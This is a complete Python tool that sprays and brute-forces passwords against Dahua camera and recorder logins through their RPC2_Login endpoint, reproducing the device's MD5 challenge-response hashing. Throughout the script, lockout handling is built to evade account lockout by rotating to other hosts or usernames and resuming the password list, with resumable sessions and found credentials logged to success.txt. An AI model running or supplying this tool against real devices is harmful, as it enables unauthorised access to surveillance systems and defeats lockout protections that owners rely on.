#!/usr/bin/env python3
"""
Dahua multi-host credential tester — smart lockout routing + resume.

TWO MODES depending on --user argument:

  Single-username mode  (--user admin  OR  --user file-with-1-line.txt)
  ─────────────────────────────────────────────────────────────────────
  • Try every password against host-1.
  • On lockout → move to host-2, SAME username, continue passwords from
    where we left off (NOT from the beginning).
  • Cycle through ALL hosts; after the last host wrap back to host-1.
  • Keep rotating until every password has been tried on every host.
  • STOP IMMEDIATELY on first success.

  Multi-username mode   (--user users.txt  with 2+ lines)
  ─────────────────────────────────────────────────────────────────────
  • Try every password for username-1 on the current host.
  • On lockout → switch to username-2, SAME host, continue passwords.
  • All usernames locked on this host → move to next host.
  • Do NOT carry over lockout state to the next host.
  • STOP IMMEDIATELY on first success.

CTRL+C:
  • Prints exact host / user / password line numbers currently running.
  • Saves a session file (dahua_session.json by default) automatically.
  • Resume with:  --continue dahua_session.json

SUCCESS:
  • Stops immediately, prints the credential.
  • Appends to success.txt in real time (one line per hit).
  • Session file is also updated so you know where to resume.

Usage:
  python3 dahua_spray.py --host hosts.txt --user admin     --password passwords.txt
  python3 dahua_spray.py --host hosts.txt --user users.txt --password passwords.txt
  python3 dahua_spray.py --host hosts.txt --user admin     --password passwords.txt \\
      --continue dahua_session.json
"""

import argparse
import hashlib
import json
import os
import signal
import socket
import sys
import time
import urllib.request
import urllib.error
from collections import defaultdict
from datetime import datetime


# ── ANSI colours ─────────────────────────────────────────────────────────────
USE_COLOUR = sys.stdout.isatty()

def _c(code, text):
    return f"\033[{code}m{text}\033[0m" if USE_COLOUR else text

def ok(msg):    print(_c("92",  f"[+] {msg}"), flush=True)
def err(msg):   print(_c("91",  f"[-] {msg}"), flush=True)
def warn(msg):  print(_c("93",  f"[!] {msg}"), flush=True)
def info(msg):  print(_c("96",  f"[*] {msg}"), flush=True)
def head(msg):  print(_c("95",  msg),           flush=True)
def bold(msg):  print(_c("1",   msg),           flush=True)


# ── Shared state (updated every attempt, read by signal handler) ──────────────
_state: dict = {}
SESSION_FILE = "dahua_session.json"   # overridden by --session flag
SUCCESS_FILE = "success.txt"


# ── Session helpers ───────────────────────────────────────────────────────────
def save_session(path: str, state: dict) -> None:
    """Write current position to session file (always replace)."""
    payload = {
        "saved_at":  datetime.now().isoformat(timespec="seconds"),
        "host_line": state.get("host_line"),
        "user_line": state.get("user_line"),
        "pass_line": state.get("pass_line"),
        "host":      state.get("host"),
        "user":      state.get("user"),
        "password":  state.get("password"),
        "mode":      state.get("mode", "unknown"),
    }
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(payload, fh, indent=2)


def load_session(path: str) -> tuple:
    """Load a session file and return (host_line, user_line, pass_line) 1-based."""
    if not os.path.isfile(path):
        err(f"Session file not found: {path}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8") as fh:
        data = json.load(fh)
    h = data.get("host_line")
    u = data.get("user_line")
    p = data.get("pass_line")
    if None in (h, u, p):
        err(f"Session file is missing fields (host_line/user_line/pass_line): {path}")
        sys.exit(1)
    info(f"Loaded session: host={h}, user={u}, pass={p}  "
         f"(was testing {data.get('host')} / {data.get('user')} / {data.get('password')})")
    return int(h), int(u), int(p)


def append_success(host: str, username: str, password: str) -> None:
    """Append a found credential to success.txt immediately."""
    line = (f"[{datetime.now().isoformat(timespec='seconds')}]  "
            f"{host}  {username}:{password}\n")
    with open(SUCCESS_FILE, "a", encoding="utf-8") as fh:
        fh.write(line)


# ── Signal handler ────────────────────────────────────────────────────────────
def _sigint_handler(sig, frame):
    print(flush=True)
    warn("Interrupted by Ctrl+C")

    if _state:
        h_ln = _state.get("host_line", "?")
        u_ln = _state.get("user_line", "?")
        p_ln = _state.get("pass_line", "?")
        host = _state.get("host",      "?")
        user = _state.get("user",      "?")
        pw   = _state.get("password",  "?")

        # Save session file
        try:
            save_session(SESSION_FILE, _state)
            session_saved = True
        except Exception as e:
            session_saved = False
            warn(f"Could not save session file: {e}")

        print(flush=True)
        head("╔══════════════════════════════════════════════════════╗")
        head("║              CURRENT POSITION                        ║")
        head("╠══════════════════════════════════════════════════════╣")
        head(f"║  Host     (line {str(h_ln).ljust(4)}) : {host}")
        head(f"║  Username (line {str(u_ln).ljust(4)}) : {user}")
        head(f"║  Password (line {str(p_ln).ljust(4)}) : {pw}")
        head("╠══════════════════════════════════════════════════════╣")
        if session_saved:
            head(f"║  Session saved → {SESSION_FILE}")
            head(f"║  Resume with:  --continue {SESSION_FILE}")
        else:
            head(f"║  Resume with:  --continue {h_ln} {u_ln} {p_ln}")
        head("╚══════════════════════════════════════════════════════╝")

    found = _state.get("successes", [])
    if found:
        print(flush=True)
        ok(f"Credentials found so far ({len(found)}):")
        for r in found:
            ok(f"  {r['host']}  {r['username']}:{r['password']}")
        ok(f"Also saved in: {SUCCESS_FILE}")

    sys.exit(130)


signal.signal(signal.SIGINT, _sigint_handler)


# ── Exception used to bubble a success up through nested loops ────────────────
class SuccessFound(Exception):
    """Raised immediately when a valid credential is found."""
    def __init__(self, host, username, password):
        self.host     = host
        self.username = username
        self.password = password


# ── File helpers ──────────────────────────────────────────────────────────────
def load_lines(path: str) -> list:
    if not os.path.isfile(path):
        err(f"File not found: {path}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8") as fh:
        return [
            ln.strip()
            for ln in fh
            if ln.strip() and not ln.strip().startswith("#")
        ]


# ── Network helpers ───────────────────────────────────────────────────────────
def tcp_open(host: str, port: int = 80, timeout: float = 2.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False


# ── Dahua RPC2 authenticator ──────────────────────────────────────────────────
class LockoutError(Exception):
    def __init__(self, remain_seconds: int):
        self.remain_seconds = remain_seconds
        super().__init__(f"Locked for {remain_seconds}s")


class DahuaAuth:
    def __init__(self, host: str, timeout: float = 5.0):
        self.url     = f"http://{host}/RPC2_Login"
        self.timeout = timeout
        self._id     = 0

    def _post(self, payload: dict) -> dict:
        self._id += 1
        payload["id"] = self._id
        data = json.dumps(payload).encode()
        req  = urllib.request.Request(
            self.url, data=data,
            headers={"Content-Type": "application/json"},
        )
        with urllib.request.urlopen(req, timeout=self.timeout) as r:
            return json.loads(r.read().decode())

    def try_login(self, username: str, password: str) -> bool:
        # Step 1 — get challenge
        r1      = self._post({
            "method": "global.login",
            "params": {"userName": username, "password": "",
                       "clientType": "Web3.0"},
        })
        realm   = r1.get("params", {}).get("realm")
        random_ = r1.get("params", {}).get("random")
        session = r1.get("session")
        if not (realm and random_):
            raise ValueError(f"Unexpected challenge: {r1}")

        # Step 2 — hash and submit
        inner = hashlib.md5(
            f"{username}:{realm}:{password}".encode()
        ).hexdigest().upper()
        phash = hashlib.md5(
            f"{username}:{random_}:{inner}".encode()
        ).hexdigest().upper()

        r2 = self._post({
            "method": "global.login",
            "params": {"userName": username, "password": phash,
                       "clientType": "Web3.0", "authorityType": "Default"},
            "session": session,
        })

        if r2.get("result") is True:
            return True

        p      = r2.get("params", {})
        remain = p.get("remainLoginTimes", 1)
        lock_s = p.get("remainLockSecond", 0)
        ecode  = r2.get("error", {}).get("code", 0)

        if lock_s > 0 or remain == 0 or ecode == 268632081:
            raise LockoutError(max(lock_s, 1))

        return False


# ── Shared attempt helper ─────────────────────────────────────────────────────
def _show(h_ln, tot_h, host, u_ln, tot_u, user, p_ln, tot_p, pw):
    info(
        f"  H[{h_ln}/{tot_h}] {host:<18}"
        f"  U[{u_ln}/{tot_u}] {user:<12}"
        f"  P[{p_ln}/{tot_p}] {pw}"
    )


def _handle_success(host, username, password, successes):
    """
    Called the moment a valid credential is confirmed.
    Writes to success.txt, updates state, prints banner, raises SuccessFound.
    """
    record = {
        "host": host, "username": username, "password": password,
        "timestamp": datetime.now().isoformat(timespec="seconds"),
    }
    successes.append(record)
    _state["successes"] = successes

    # Append to success.txt immediately
    append_success(host, username, password)

    # Big success banner
    print(flush=True)
    bold("╔══════════════════════════════════════════════════════╗")
    bold("║                  ✓  FOUND  ✓                         ║")
    bold("╠══════════════════════════════════════════════════════╣")
    bold(f"║  Host     : {host}")
    bold(f"║  Username : {username}")
    bold(f"║  Password : {password}")
    bold(f"║  Saved to : {SUCCESS_FILE}")
    bold("╚══════════════════════════════════════════════════════╝")
    print(flush=True)

    raise SuccessFound(host, username, password)


# ══════════════════════════════════════════════════════════════════════════════
#  MODE 1 — SINGLE USERNAME  (rotate hosts on lockout, wrap around)
# ══════════════════════════════════════════════════════════════════════════════
def run_single_user(hosts, username, passwords, delay, http_timeout,
                    start_host_idx, start_pass_idx):
    successes = []
    total_h   = len(hosts)
    total_p   = len(passwords)
    tried_on  = defaultdict(set)   # host_idx → set of pass indices tried

    _state["mode"] = "single"

    head(f"\n{'─'*60}")
    head(f"  MODE: SINGLE-USER  |  user='{username}'")
    head(f"  Hosts={total_h}  Passwords={total_p}")
    head(f"  Starting → host line {start_host_idx+1}, pass line {start_pass_idx+1}")
    head(f"{'─'*60}\n")

    h_idx    = start_host_idx
    p_cursor = start_pass_idx
    rotations = 0

    try:
        while True:
            # Done when all passwords tried on all hosts
            if all(len(tried_on[i]) >= total_p for i in range(total_h)):
                info("All passwords tried on all hosts — done.")
                break

            host   = hosts[h_idx]
            h_line = h_idx + 1

            info(f"── Host [{h_line}/{total_h}] {host} ─────────────────────")

            if not tcp_open(host, port=80, timeout=2.0):
                warn(f"  {host}: unreachable, skipping.")
                h_idx = (h_idx + 1) % total_h
                rotations += 1
                if rotations > total_h * (total_p + 1):
                    warn("Safety limit reached — stopping.")
                    break
                continue

            auth   = DahuaAuth(host, timeout=http_timeout)
            locked = False
            p_idx  = p_cursor

            while True:
                if p_idx >= total_p:
                    untried = [i for i in range(p_cursor)
                               if i not in tried_on[h_idx]]
                    if untried:
                        p_idx = untried[0]
                    else:
                        break

                password = passwords[p_idx]
                p_line   = p_idx + 1

                if p_idx in tried_on[h_idx]:
                    p_idx += 1
                    continue

                _state.update({
                    "host": host,      "host_line": h_line,
                    "user": username,  "user_line": 1,
                    "password": password, "pass_line": p_line,
                    "successes": successes,
                })

                _show(h_line, total_h, host,
                      1, 1, username,
                      p_line, total_p, password)

                try:
                    if auth.try_login(username, password):
                        # ── SUCCESS: stop immediately ──
                        _handle_success(host, username, password, successes)

                    else:
                        err(f"  ✗ fail")

                    tried_on[h_idx].add(p_idx)
                    p_idx += 1
                    time.sleep(delay)

                except LockoutError as lk:
                    warn(f"  LOCKED ({lk.remain_seconds}s) — next host, "
                         f"continuing from pass line {p_line}")
                    tried_on[h_idx].add(p_idx)
                    p_cursor = p_idx
                    locked   = True
                    break

                except (urllib.error.URLError, OSError, ValueError) as e:
                    warn(f"  ERROR: {e}")
                    tried_on[h_idx].add(p_idx)
                    p_idx += 1
                    time.sleep(delay)

            if not locked:
                p_cursor = 0

            h_idx = (h_idx + 1) % total_h
            rotations += 1

    except SuccessFound:
        pass   # clean exit after success banner

    return successes


# ══════════════════════════════════════════════════════════════════════════════
#  MODE 2 — MULTI-USERNAME  (rotate usernames on lockout, move host when all locked)
# ══════════════════════════════════════════════════════════════════════════════
def run_multi_user(hosts, usernames, passwords, delay, http_timeout,
                   start_host_idx, start_user_idx, start_pass_idx):
    successes = []
    total_h   = len(hosts)
    total_u   = len(usernames)
    total_p   = len(passwords)

    _state["mode"] = "multi"

    head(f"\n{'─'*60}")
    head(f"  MODE: MULTI-USER  |  users={total_u}")
    head(f"  Hosts={total_h}  Passwords={total_p}")
    head(f"  Starting → host line {start_host_idx+1}, "
         f"user line {start_user_idx+1}, pass line {start_pass_idx+1}")
    head(f"{'─'*60}\n")

    try:
        for h_idx in range(start_host_idx, total_h):
            host   = hosts[h_idx]
            h_line = h_idx + 1

            head(f"── Host [{h_line}/{total_h}] {host} ─────────────────────")

            if not tcp_open(host, port=80, timeout=2.0):
                warn(f"  {host}: unreachable, skipping.")
                continue

            auth         = DahuaAuth(host, timeout=http_timeout)
            locked_users = set()

            u_start = start_user_idx if h_idx == start_host_idx else 0
            p_start = start_pass_idx if h_idx == start_host_idx else 0

            for u_idx in range(u_start, total_u):
                username = usernames[u_idx]
                u_line   = u_idx + 1

                if u_idx in locked_users:
                    info(f"  Skip locked user: {username}")
                    continue

                p_cursor = p_start if u_idx == u_start else 0

                for p_idx in range(p_cursor, total_p):
                    password = passwords[p_idx]
                    p_line   = p_idx + 1

                    _state.update({
                        "host": host,         "host_line": h_line,
                        "user": username,     "user_line": u_line,
                        "password": password, "pass_line": p_line,
                        "successes": successes,
                    })

                    _show(h_line, total_h, host,
                          u_line, total_u, username,
                          p_line, total_p, password)

                    try:
                        if auth.try_login(username, password):
                            # ── SUCCESS: stop immediately ──
                            _handle_success(host, username, password, successes)

                        else:
                            err(f"  ✗ fail")
                        time.sleep(delay)

                    except LockoutError as lk:
                        warn(f"  LOCKED ({lk.remain_seconds}s)  "
                             f"user='{username}' — switching username")
                        locked_users.add(u_idx)
                        p_start = p_idx
                        break

                    except (urllib.error.URLError, OSError, ValueError) as e:
                        warn(f"  ERROR: {e}")
                        time.sleep(delay)

            all_locked = len(locked_users) >= total_u - u_start
            if all_locked:
                warn(f"  All users locked on {host} — moving to next host.\n")
            else:
                info(f"  Finished {host}.\n")

    except SuccessFound:
        pass   # clean exit after success banner

    return successes


# ── Entry point ───────────────────────────────────────────────────────────────
def main():
    global SESSION_FILE

    parser = argparse.ArgumentParser(
        description="Dahua credential tester — lockout-aware, Ctrl+C resumable",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("--host",     required=True, metavar="FILE",
                        help="File with one host/IP per line")
    parser.add_argument("--user",     required=True, metavar="FILE_OR_NAME",
                        help="Single username (e.g. admin) OR path to a users file")
    parser.add_argument("--password", required=True, metavar="FILE",
                        help="File with one password per line")
    parser.add_argument("--delay",    type=float, default=1.0, metavar="SEC",
                        help="Delay between attempts in seconds (default: 1.0)")
    parser.add_argument("--timeout",  type=float, default=5.0, metavar="SEC",
                        help="HTTP timeout in seconds (default: 5.0)")
    parser.add_argument("--output",   metavar="FILE", default=None,
                        help="Write found credentials to this JSON file at the end")
    parser.add_argument("--session",  metavar="FILE", default="dahua_session.json",
                        help="Session file path for Ctrl+C save/resume "
                             "(default: dahua_session.json)")
    parser.add_argument("--continue", dest="resume", metavar="FILE_OR_3NUMS",
                        nargs="+",
                        help="Resume: pass a session file  OR  3 numbers "
                             "HOST_LINE USER_LINE PASS_LINE")
    args = parser.parse_args()

    SESSION_FILE = args.session   # let signal handler know the path

    # ── Load lists ────────────────────────────────────────────────────────────
    hosts     = load_lines(args.host)
    passwords = load_lines(args.password)

    if not hosts:
        err("No hosts in host file."); sys.exit(1)
    if not passwords:
        err("No passwords in password file."); sys.exit(1)

    if os.path.isfile(args.user):
        usernames   = load_lines(args.user)
        single_mode = len(usernames) == 1
        username    = usernames[0] if single_mode else None
    else:
        single_mode = True
        username    = args.user
        usernames   = [username]

    # ── Parse --continue ──────────────────────────────────────────────────────
    start_h = start_u = start_p = 0

    if args.resume:
        rv = args.resume
        if len(rv) == 1:
            # Session file path
            sh, su, sp = load_session(rv[0])
            start_h = max(0, sh - 1)
            start_u = max(0, su - 1)
            start_p = max(0, sp - 1)
        elif len(rv) == 3:
            try:
                sh, su, sp = int(rv[0]), int(rv[1]), int(rv[2])
            except ValueError:
                err("--continue with 3 values needs integers: HOST_LINE USER_LINE PASS_LINE")
                sys.exit(1)
            start_h = max(0, sh - 1)
            start_u = max(0, su - 1)
            start_p = max(0, sp - 1)
        else:
            err("--continue takes either 1 argument (session file) or 3 (line numbers)")
            sys.exit(1)

        if start_h >= len(hosts):
            err(f"Host line out of range (file has {len(hosts)} entries).")
            sys.exit(1)
        if start_u >= len(usernames):
            err(f"User line out of range (file has {len(usernames)} entries).")
            sys.exit(1)
        if start_p >= len(passwords):
            err(f"Pass line out of range (file has {len(passwords)} entries).")
            sys.exit(1)

    # ── Banner ────────────────────────────────────────────────────────────────
    mode_label = "SINGLE-USER" if single_mode else "MULTI-USER"
    head("\n╔══════════════════════════════════════════════════════╗")
    head(f"║   Dahua Credential Tester   [{mode_label}]")
    head("╠══════════════════════════════════════════════════════╣")
    info(f"  Hosts      : {len(hosts)}")
    info(f"  Users      : {len(usernames)}  "
         f"({'direct: ' + username if single_mode else args.user})")
    info(f"  Passwords  : {len(passwords)}")
    info(f"  Delay      : {args.delay}s   Timeout: {args.timeout}s")
    info(f"  Session    : {SESSION_FILE}  (auto-saved on Ctrl+C)")
    info(f"  Successes  : {SUCCESS_FILE}  (appended immediately on hit)")
    info(f"  Stops      : immediately on first success")
    info(f"  Ctrl+C     : saves session + shows resume command")
    head("╚══════════════════════════════════════════════════════╝\n")

    t0 = time.time()

    if single_mode:
        results = run_single_user(
            hosts, username, passwords,
            delay=args.delay, http_timeout=args.timeout,
            start_host_idx=start_h,
            start_pass_idx=start_p,
        )
    else:
        results = run_multi_user(
            hosts, usernames, passwords,
            delay=args.delay, http_timeout=args.timeout,
            start_host_idx=start_h,
            start_user_idx=start_u,
            start_pass_idx=start_p,
        )

    elapsed = time.time() - t0

    # ── Final summary ─────────────────────────────────────────────────────────
    print()
    head("╔══════════════════════════════════════════════════════╗")
    head("║   FINAL RESULTS")
    head("╠══════════════════════════════════════════════════════╣")
    if results:
        ok(f"Found {len(results)} credential(s) in {elapsed:.1f}s:")
        for r in results:
            ok(f"  {r['host']:20}  {r['username']}:{r['password']}")
        ok(f"Saved in: {SUCCESS_FILE}")
        if args.output:
            with open(args.output, "w", encoding="utf-8") as fh:
                json.dump(results, fh, indent=2)
            ok(f"JSON also saved → {args.output}")
    else:
        warn(f"No credentials found after {elapsed:.1f}s.")
    head("╚══════════════════════════════════════════════════════╝")


if __name__ == "__main__":
    main()
